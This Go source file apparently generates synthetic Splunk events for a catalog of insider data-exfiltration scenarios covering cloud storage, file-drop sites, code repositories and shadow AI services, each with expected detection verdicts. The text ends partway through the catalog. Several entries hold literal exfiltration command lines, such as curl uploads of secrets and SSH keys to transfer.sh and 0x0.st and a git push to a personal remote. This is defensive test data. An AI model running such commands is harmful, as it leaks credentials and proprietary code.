package datagen

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"strings"
	"time"

	"logccino/internal/splunk"
)

// ExfilTypeSpec defines one distinct data exfiltration scenario in the 100-type catalog.
type ExfilTypeSpec struct {
	TypeID            string `json:"type_id"`
	Category          string `json:"category"`
	CategoryLabel     string `json:"category_label"`
	Name              string `json:"name"`
	MITRE             string `json:"mitre"`
	InsiderMatrix     string `json:"insider_matrix"`
	PersonaIndex      int    `json:"persona_index"`
	Channel           string `json:"channel"`
	DestinationDomain string `json:"destination_domain"`
	DestIP            string `json:"dest_ip"`
	DestPort          int    `json:"dest_port"`
	Protocol          string `json:"protocol"`
	URLPath           string `json:"url_path"`
	FileName          string `json:"file_name"`
	BaseBytesOut      int64  `json:"base_bytes_out"`
	Action            string `json:"action"` // alert or blocked
	PolicyName        string `json:"policy_name"`
	Severity          string `json:"severity"`         // critical, high, medium
	ExpectedVerdict   string `json:"expected_verdict"` // true_positive, escalate, request_justification
	Description       string `json:"description"`
	EmitDLP           bool   `json:"emit_dlp"`
	EmitProxy         bool   `json:"emit_proxy"`
	EmitEDR           bool   `json:"emit_edr"`
	EmitFW            bool   `json:"emit_fw"`
	ProcessName       string `json:"process_name,omitempty"`
	ParentProcess     string `json:"parent_process,omitempty"`
	CommandLine       string `json:"command_line,omitempty"`
}

// GeneratedEvent represents one structured Splunk event targeted at an explicit index and sourcetype.
type GeneratedEvent struct {
	Index      string
	Sourcetype string
	Payload    map[string]any
}

type persona struct {
	User  string
	Host  string
	SrcIP string
	Dept  string
	Role  string
}

var corpPersonas = []persona{
	{User: "user-hong", Host: "corp-pc-0042", SrcIP: "10.0.20.42", Dept: "finance", Role: "senior_auditor"},
	{User: "user-kim", Host: "corp-pc-0077", SrcIP: "10.0.20.77", Dept: "engineering", Role: "backend_dev"},
	{User: "user-lee", Host: "corp-pc-0099", SrcIP: "10.0.20.99", Dept: "hr", Role: "hr_manager"},
	{User: "jdoe@corp.internal", Host: "corp-win-finance-02", SrcIP: "10.0.21.12", Dept: "finance", Role: "fpna_lead"},
	{User: "asmith@corp.internal", Host: "corp-mac-eng-09", SrcIP: "10.0.22.19", Dept: "platform", Role: "staff_sre"},
	{User: "mrodriguez@corp.internal", Host: "corp-win-hr-05", SrcIP: "10.0.23.15", Dept: "people_ops", Role: "payroll_specialist"},
	{User: "klee@corp.internal", Host: "corp-win-sec-01", SrcIP: "10.0.24.11", Dept: "security", Role: "iam_admin"},
	{User: "dev-park@corp.internal", Host: "corp-linux-dev-14", SrcIP: "10.0.25.14", Dept: "rnd", Role: "ml_engineer"},
	{User: "sec-choi@corp.internal", Host: "corp-win-ops-03", SrcIP: "10.0.26.23", Dept: "infra", Role: "dba_operator"},
	{User: "contractor-han@corp.internal", Host: "corp-vdi-ext-08", SrcIP: "10.0.27.38", Dept: "vendor", Role: "external_contractor"},
}

// ExfilCatalog returns all 100 distinct data exfiltration scenarios (10 categories x 10 types).
func ExfilCatalog() []ExfilTypeSpec {
	return []ExfilTypeSpec{
		// =========================================================================
		// Category 1: cloud_storage (개인/비인가 클라우드 스토리지 반출 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-001", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Personal Dropbox Archive Sync", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 0,
			Channel: "cloud_sync", DestinationDomain: "dropbox.com", DestIP: "162.125.248.18", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/2/files/upload", FileName: "Q4_Consolidated_Audit_Ledger.xlsx", BaseBytesOut: 14820400,
			Action: "alert", PolicyName: "DLP_PERSONAL_CLOUD_UPLOAD", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Personal Dropbox client/web upload of confidential quarterly audit ledger",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-002", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Personal Google Drive Bulk Upload", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 1,
			Channel: "web_upload", DestinationDomain: "drive.google.com", DestIP: "142.250.207.14", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload/drive/v3/files", FileName: "core_payment_gateway_src.tar.gz", BaseBytesOut: 38400120,
			Action: "alert", PolicyName: "DLP_PERSONAL_GDRIVE_EXFIL", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Source code archive uploaded to personal consumer Google Drive outside corporate tenant",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-003", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Consumer OneDrive Personal Sync", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 2,
			Channel: "cloud_sync", DestinationDomain: "onedrive.live.com", DestIP: "13.107.42.12", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/v1.0/me/drive/root:/upload", FileName: "employee_compensation_2026.csv", BaseBytesOut: 6420900,
			Action: "alert", PolicyName: "DLP_CONSUMER_ONEDRIVE", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "HR compensation spreadsheet synchronized to non-corporate consumer OneDrive",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-004", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Mega.nz Encrypted Cloud Exfiltration", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 3,
			Channel: "web_upload", DestinationDomain: "mega.nz", DestIP: "66.203.125.15", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/ul/upload_chunk", FileName: "mna_target_valuation_model.xlsx", BaseBytesOut: 27450000,
			Action: "blocked", PolicyName: "DLP_PROHIBITED_ENCRYPTED_CLOUD", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Confidential M&A valuation model uploaded to Mega.nz end-to-end encrypted storage",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-005", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "External Box.com Folder Share", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "cloud_sync", DestinationDomain: "app.box.com", DestIP: "107.152.26.197", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/2.0/files/content", FileName: "prod_terraform_state_backup.zip", BaseBytesOut: 19230100,
			Action: "alert", PolicyName: "DLP_EXTERNAL_BOX_SHARE", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Infrastructure Terraform state containing secrets uploaded to external Box account",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-006", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Apple iCloud Drive Desktop Mirror", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "cloud_sync", DestinationDomain: "icloud.com", DestIP: "17.253.144.10", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/ckdatabase/api/client/upload", FileName: "ios_signing_certs_bundle.p12", BaseBytesOut: 4120500,
			Action: "alert", PolicyName: "DLP_ICLOUD_SYNC_KEY_MATERIAL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Code signing certificates synced via personal Apple iCloud Drive",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-007", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "pCloud Anonymous Backup Upload", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "web_upload", DestinationDomain: "my.pcloud.com", DestIP: "45.131.244.20", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/uploadfile", FileName: "llm_finetune_customer_prompts.jsonl", BaseBytesOut: 52890000,
			Action: "blocked", PolicyName: "DLP_PCLOUD_BLOCKED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Proprietary AI training dataset uploaded to offshore pCloud storage",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-008", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Yandex Disk Cross-Border Upload", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 9,
			Channel: "web_upload", DestinationDomain: "disk.yandex.com", DestIP: "77.88.21.119", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload-target", FileName: "internal_network_ipam_export.csv", BaseBytesOut: 8740200,
			Action: "blocked", PolicyName: "DLP_FOREIGN_CLOUD_PROHIBITED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Internal IPAM and network architecture exported to foreign Yandex Disk",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-009", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Baidu Netdisk Client Exfiltration", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 9,
			Channel: "cloud_sync", DestinationDomain: "pan.baidu.com", DestIP: "110.242.68.66", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/rest/2.0/pcs/file", FileName: "semiconductor_mask_cad_v4.7z", BaseBytesOut: 64120000,
			Action: "blocked", PolicyName: "DLP_BAIDU_NETDISK_PROHIBITED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "R&D CAD blueprints transferred via Baidu Netdisk client",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-010", Category: "cloud_storage", CategoryLabel: "비인가 클라우드 스토리지",
			Name: "Naver MyBox Personal Upload", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 5,
			Channel: "web_upload", DestinationDomain: "mybox.naver.com", DestIP: "125.209.222.141", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/files/upload", FileName: "partner_contract_signed_2026.pdf", BaseBytesOut: 9320100,
			Action: "alert", PolicyName: "DLP_DOMESTIC_PERSONAL_CLOUD", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "Signed partner agreement uploaded to personal Naver MyBox drive",
			EmitDLP:     true, EmitProxy: true,
		},

		// =========================================================================
		// Category 2: public_converter_host (공용 파일 변환/익명 임시 호스트 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-011", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "Untrusted Online PDF Converter Upload", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 0,
			Channel: "web_converter", DestinationDomain: "convert-pdf-online-free.biz", DestIP: "198.51.100.77", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/convert/xlsx-to-pdf", FileName: "Q3_Financial_Audit_Report.xlsx", BaseBytesOut: 4520000,
			Action: "alert", PolicyName: "DLP_UNTRUSTED_CONVERTER", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Confidential financial audit spreadsheet uploaded to prohibited free online converter",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-012", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "iLovePDF Public Merge Upload", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 2,
			Channel: "web_converter", DestinationDomain: "ilovepdf.com", DestIP: "104.18.22.41", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/v1/upload", FileName: "board_meeting_confidential_pack.pdf", BaseBytesOut: 7810000,
			Action: "alert", PolicyName: "DLP_PUBLIC_PDF_TOOL", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "Executive board briefing PDF uploaded to public iLovePDF service",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-013", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "Smallpdf Public Compression Upload", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 5,
			Channel: "web_converter", DestinationDomain: "smallpdf.com", DestIP: "54.246.112.19", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/tasks/compress", FileName: "salary_adjustment_2026_final.pdf", BaseBytesOut: 5310400,
			Action: "alert", PolicyName: "DLP_PUBLIC_PDF_COMPRESS", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "HR salary adjustment dossier sent to external Smallpdf web compressor",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-014", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "WeTransfer Anonymous Bundle Transfer", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 1,
			Channel: "web_upload", DestinationDomain: "wetransfer.com", DestIP: "52.208.144.33", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/v4/transfers/link", FileName: "customer_crm_export_120k.zip", BaseBytesOut: 44120000,
			Action: "blocked", PolicyName: "DLP_WETRANSFER_LARGE_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Large customer CRM archive staged for anonymous WeTransfer download link",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-015", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "AnonFiles Mirror Secret Drop", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 3,
			Channel: "web_upload", DestinationDomain: "anonfiles-mirror.net", DestIP: "185.220.101.44", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/upload", FileName: "Daily_Revenue_Report_Confidential.xlsx", BaseBytesOut: 15420310,
			Action: "blocked", PolicyName: "FIN_CONFIDENTIAL_UPLOAD", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Internal quarterly financial projections uploaded to anonymous file locker",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-016", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "SendSpace External Archive Drop", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "web_upload", DestinationDomain: "sendspace.com", DestIP: "208.74.66.12", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/upload", FileName: "patent_draft_robotics_2026.docx", BaseBytesOut: 11250000,
			Action: "alert", PolicyName: "DLP_ANONYMOUS_FILE_SHARE", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Unpublished patent application uploaded to SendSpace public hosting",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-017", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "Gofile.io Temporary Leak Upload", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 6,
			Channel: "web_upload", DestinationDomain: "store1.gofile.io", DestIP: "178.32.140.88", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/contents/uploadfile", FileName: "iam_ad_ldap_dump_prod.ldif", BaseBytesOut: 22900400,
			Action: "blocked", PolicyName: "DLP_GOFILE_PROHIBITED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Active Directory LDIF export pushed to ephemeral gofile.io storage",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-018", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "Transfer.sh CLI Curl Upload", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "script_http", DestinationDomain: "transfer.sh", DestIP: "144.76.136.153", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/secrets_backup.tar.gz", FileName: "secrets_backup.tar.gz", BaseBytesOut: 5620000,
			Action: "alert", PolicyName: "DLP_CLI_EPHEMERAL_UPLOAD", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Secrets archive uploaded directly via HTTP PUT to transfer.sh",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "curl", ParentProcess: "bash", CommandLine: "curl --upload-file /tmp/secrets_backup.tar.gz https://transfer.sh/secrets_backup.tar.gz",
		},
		{
			TypeID: "EXF-019", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "File.io One-Time Burn Exfiltration", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 8,
			Channel: "web_upload", DestinationDomain: "file.io", DestIP: "34.197.221.110", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/", FileName: "prod_db_credentials_vault.json", BaseBytesOut: 2150000,
			Action: "alert", PolicyName: "DLP_EPHEMERAL_BURN_HOST", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Database credential JSON pushed to single-download self-destructing file.io",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-020", Category: "public_converter_host", CategoryLabel: "공용 변환·임시 공유 사이트",
			Name: "0x0.st Null Pointer CLI Drop", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "script_http", DestinationDomain: "0x0.st", DestIP: "159.69.146.99", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/", FileName: "ssh_private_keys_prod.zip", BaseBytesOut: 3480000,
			Action: "alert", PolicyName: "DLP_ANONYMOUS_CLI_DROP", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Production SSH private keys posted via curl multipart upload to 0x0.st",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "curl", ParentProcess: "zsh", CommandLine: "curl -F file=@/tmp/ssh_private_keys_prod.zip https://0x0.st",
		},

		// =========================================================================
		// Category 3: code_repo_paste (소스코드 저장소·페이스트 사이트 유출 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-021", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Pastebin Raw Source & Key Paste", MITRE: "T1567.001", InsiderMatrix: "IT-EXF-01", PersonaIndex: 1,
			Channel: "paste_site", DestinationDomain: "pastebin.com", DestIP: "104.20.67.143", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/api_post.php", FileName: "aws_access_keys_prod.txt", BaseBytesOut: 1450000,
			Action: "blocked", PolicyName: "DLP_PASTEBIN_PROHIBITED", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Internal source snippets and AWS access keys posted to public Pastebin",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-022", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Public GitHub Gist Secret Leak", MITRE: "T1567.001", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "code_repo", DestinationDomain: "gist.github.com", DestIP: "140.82.121.4", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/gists", FileName: "jwt_signing_secret_config.yaml", BaseBytesOut: 1920000,
			Action: "alert", PolicyName: "DLP_GITHUB_GIST_EXFIL", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "JWT signing configuration uploaded to external GitHub Gist",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-023", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Personal GitHub Public Repo Push", MITRE: "T1567.001", InsiderMatrix: "IT-COL-02", PersonaIndex: 1,
			Channel: "code_repo", DestinationDomain: "github.com", DestIP: "140.82.121.3", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/personal-user/corp-billing-core.git/git-receive-pack", FileName: "corp-billing-core-mirror.pack", BaseBytesOut: 36500000,
			Action: "alert", PolicyName: "DLP_UNAPPROVED_GIT_REMOTE", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Git push of corporate billing repository to unauthorized personal GitHub remote",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "git", ParentProcess: "bash", CommandLine: "git push https://github.com/personal-user/corp-billing-core.git --all",
		},
		{
			TypeID: "EXF-024", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Personal GitLab Mirror Exfiltration", MITRE: "T1567.001", InsiderMatrix: "IT-COL-02", PersonaIndex: 7,
			Channel: "code_repo", DestinationDomain: "gitlab.com", DestIP: "172.65.251.78", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/ext-mirror/ai-inference-engine.git", FileName: "ai-inference-engine-bundle.git", BaseBytesOut: 58200000,
			Action: "alert", PolicyName: "DLP_PERSONAL_GITLAB_PUSH", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Proprietary AI inference engine mirrored to personal GitLab.com project",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-025", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Bitbucket External Repository Sync", MITRE: "T1567.001", InsiderMatrix: "IT-COL-02", PersonaIndex: 9,
			Channel: "code_repo", DestinationDomain: "bitbucket.org", DestIP: "104.192.141.1", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/vendor-backup/fintech-sdk.git", FileName: "fintech-sdk-full.zip", BaseBytesOut: 21800000,
			Action: "alert", PolicyName: "DLP_BITBUCKET_EXTERNAL_PUSH", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Contractor pushed internal fintech SDK archive to external Bitbucket workspace",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-026", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Hastebin Internal Stacktrace & Token Dump", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "paste_site", DestinationDomain: "hastebin.com", DestIP: "104.21.48.92", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/documents", FileName: "k8s_kubeconfig_prod_tokens.txt", BaseBytesOut: 1280000,
			Action: "alert", PolicyName: "DLP_HASTEBIN_TOKEN_PASTE", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Kubernetes production kubeconfig and service tokens pasted to Hastebin",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-027", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Dpaste SQL Schema & PII Snippet", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 8,
			Channel: "paste_site", DestinationDomain: "dpaste.org", DestIP: "195.201.140.55", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/", FileName: "customer_orders_schema_sample.sql", BaseBytesOut: 1640000,
			Action: "alert", PolicyName: "DLP_DPASTE_SQL_EXFIL", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Database schema and sample customer rows posted to public dpaste.org",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-028", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Replit Cloud IDE Code Import", MITRE: "T1567.001", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "code_repo", DestinationDomain: "replit.com", DestIP: "34.111.120.14", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/graphql/uploadReplFiles", FileName: "fraud_scoring_algo_v3.py", BaseBytesOut: 4850000,
			Action: "alert", PolicyName: "DLP_PUBLIC_CLOUD_IDE", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Proprietary fraud detection Python model imported into public Replit workspace",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-029", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Rogue NPM Registry Private Package Publish", MITRE: "T1567.001", InsiderMatrix: "IT-EXF-01", PersonaIndex: 1,
			Channel: "code_repo", DestinationDomain: "registry.npmjs.org", DestIP: "104.16.25.34", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/@corp-internal/auth-middleware", FileName: "corp-internal-auth-1.4.2.tgz", BaseBytesOut: 7920000,
			Action: "blocked", PolicyName: "DLP_PUBLIC_NPM_PUBLISH", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Internal proprietary npm package published externally to public npmjs registry",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "npm", ParentProcess: "bash", CommandLine: "npm publish --access public --registry https://registry.npmjs.org",
		},
		{
			TypeID: "EXF-030", Category: "code_repo_paste", CategoryLabel: "코드 저장소·페이스트 유출",
			Name: "Docker Hub Public Container Image Push", MITRE: "T1567.001", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "code_repo", DestinationDomain: "registry-1.docker.io", DestIP: "54.198.86.24", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/v2/extuser/corp-payment-api/blobs/uploads/", FileName: "corp-payment-api-image-layer.tar", BaseBytesOut: 95400000,
			Action: "blocked", PolicyName: "DLP_PUBLIC_CONTAINER_PUSH", Severity: "critical", ExpectedVerdict: "escalate",
			Description: "Proprietary payment API container image pushed to external Docker Hub namespace",
			EmitDLP:     true, EmitProxy: true, EmitEDR: true,
			ProcessName: "docker", ParentProcess: "zsh", CommandLine: "docker push extuser/corp-payment-api:latest",
		},

		// =========================================================================
		// Category 4: shadow_ai_saas (섀도우 AI·비인가 외부 SaaS 유출 - 10종)
		// =========================================================================
		{
			TypeID: "EXF-031", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "Shadow ChatGPT Proprietary Code Upload", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 1,
			Channel: "shadow_ai", DestinationDomain: "chatgpt.com", DestIP: "104.18.32.47", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/backend-api/files", FileName: "settlement_engine_core.go", BaseBytesOut: 2650000,
			Action: "alert", PolicyName: "DLP_SHADOW_AI_CODE_LEAK", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Internal settlement engine source file uploaded to unmanaged consumer ChatGPT",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-032", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "Unmanaged External LLM API Bulk Prompting", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 7,
			Channel: "shadow_ai", DestinationDomain: "api.together.xyz", DestIP: "172.67.198.10", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/v1/chat/completions", FileName: "customer_support_pii_batch.json", BaseBytesOut: 18400000,
			Action: "alert", PolicyName: "DLP_SHADOW_LLM_API_BULK", Severity: "high", ExpectedVerdict: "true_positive",
			Description: "Automated Python script sending bulk customer PII records to external LLM inference API",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-033", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "External AI PDF Summarizer Contract Leak", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 3,
			Channel: "shadow_ai", DestinationDomain: "chatpdf.com", DestIP: "104.26.10.233", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/v1/sources/add-file", FileName: "enterprise_vendor_nda_2026.pdf", BaseBytesOut: 3890000,
			Action: "alert", PolicyName: "DLP_AI_PDF_SUMMARIZER", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Confidential enterprise NDA uploaded to external AI PDF Q&A platform",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-034", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "Online JSON/SQL Formatter PII Exposure", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 8,
			Channel: "shadow_ai", DestinationDomain: "jsonformatter.org", DestIP: "172.67.74.160", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/service/format-json", FileName: "auth_token_session_payloads.json", BaseBytesOut: 1750000,
			Action: "alert", PolicyName: "DLP_PUBLIC_FORMATTER_PII", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "Production authentication session payloads pasted into public online JSON formatter",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-035", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "External AI Translator Confidential Memo", MITRE: "T1567", InsiderMatrix: "IT-EXF-01", PersonaIndex: 0,
			Channel: "shadow_ai", DestinationDomain: "deepl.com", DestIP: "185.199.108.153", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/v2/document", FileName: "project_aurora_acquisition_brief.docx", BaseBytesOut: 3120000,
			Action: "alert", PolicyName: "DLP_EXTERNAL_TRANSLATOR_CONFIDENTIAL", Severity: "high", ExpectedVerdict: "request_justification",
			Description: "Confidential acquisition strategy document uploaded to free external translation portal",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-036", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "Personal Notion Workspace Sync", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 2,
			Channel: "saas_export", DestinationDomain: "notion.so", DestIP: "104.18.23.91", DestPort: 443, Protocol: "HTTPS",
			URLPath: "/api/v3/getUploadFileUrl", FileName: "product_roadmap_2027_confidential.md", BaseBytesOut: 5240000,
			Action: "alert", PolicyName: "DLP_PERSONAL_NOTION_UPLOAD", Severity: "medium", ExpectedVerdict: "request_justification",
			Description: "Internal 2027 product roadmap uploaded to unmanaged personal Notion workspace",
			EmitDLP:     true, EmitProxy: true,
		},
		{
			TypeID: "EXF-037", Category: "shadow_ai_saas", CategoryLabel: "섀도우 AI·외부 SaaS 유출",
			Name: "Personal Miro Architecture Diagram Export", MITRE: "T1567.002", InsiderMatrix: "IT-EXF-01", PersonaIndex: 4,
			Channel: "saas_export", DestinationDomain: "miro.com", DestIP: "18.157.99.210", DestPort: 443, Protocol: "HTTPS",
